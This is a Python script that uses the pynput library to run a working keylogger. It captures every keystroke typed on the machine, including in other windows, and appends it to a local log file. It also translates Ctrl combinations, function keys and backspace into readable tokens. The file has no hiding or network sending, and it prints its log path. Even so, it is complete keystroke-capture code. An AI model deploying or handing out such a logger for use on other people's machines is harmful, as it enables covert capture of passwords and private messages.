from pathlib import Path
from pynput.keyboard import Key, KeyCode, Listener


def start_keypen_listener(log_path: Path | str = "log.txt") -> Listener:
    """Start a pynput keyboard listener that appends keystrokes to log_path."""
    target = Path(log_path)
    target.parent.mkdir(parents=True, exist_ok=True)
    target.touch(exist_ok=True)  # exists immediately at startup

    ctrl_count = 0  # counts held Ctrl keys (handles both Ctrl_L and Ctrl_R)

    # Windows reports Ctrl+C/V/X as ASCII control chars; Linux/macOS report the letter.
    CTRL_CHAR_MAP = {
        "\x03": "C",
        "\x16": "V",
        "\x18": "X",
    }

    def _append(text: str, is_special: bool = False) -> None:
        with target.open("a", encoding="utf-8") as f:
            if is_special:
                f.write(f" {text} ")
            else:
                f.write(text)

    def write_to_file(key):
        nonlocal ctrl_count

        if key in (Key.ctrl_l, Key.ctrl_r):
            ctrl_count += 1
            return

        if ctrl_count > 0 and isinstance(key, KeyCode):
            char = key.char or ""
            if char in CTRL_CHAR_MAP:
                _append(f"[cntrl+{CTRL_CHAR_MAP[char]}]", is_special=True)
            elif char.lower() in ("c", "v", "x"):
                _append(f"[cntrl+{char.upper()}]", is_special=True)
            return

        letter = str(key).replace("'", "")

        # Function keys F1-F12 -> [fn+F1] ... [fn+F12]
        if letter.startswith("Key.f") and letter[5:].isdigit():
            n = int(letter[5:])
            if 1 <= n <= 12:
                _append(f"[fn+F{n}]", is_special=True)
                return

        if letter == "Key.space":
            _append(" ")
            return
        if letter == "Key.backspace":
            _append("[BACKSPACE]", is_special=True)
            return
        if letter == "Key.enter":
            _append("\n")
            return
        if letter in (
            "Key.shift",
            "Key.shift_l",
            "Key.shift_r",
            "Key.caps_lock",
        ):
            return

        # Other special Key.* names -> spaced bracket token
        if letter.startswith("Key."):
            _append(f"[{letter[4:].upper()}]", is_special=True)
            return

        _append(letter)

    def on_release(key):
        nonlocal ctrl_count
        if key in (Key.ctrl_l, Key.ctrl_r):
            ctrl_count = max(0, ctrl_count - 1)

    listener = Listener(on_press=write_to_file, on_release=on_release)
    listener.start()
    return listener


if __name__ == "__main__":
    import sys

    log_path = Path(sys.argv[1]) if len(sys.argv) > 1 else Path("log.txt")
    print(f"Logging to: {log_path.resolve()}")
    print("Type in ANOTHER window to test Ctrl+C and F1-F12. Ctrl+C here stops.\n")

    _listener = start_keypen_listener(log_path)
    try:
        _listener.join()
    except KeyboardInterrupt:
        _listener.stop()
        print("Stopped.")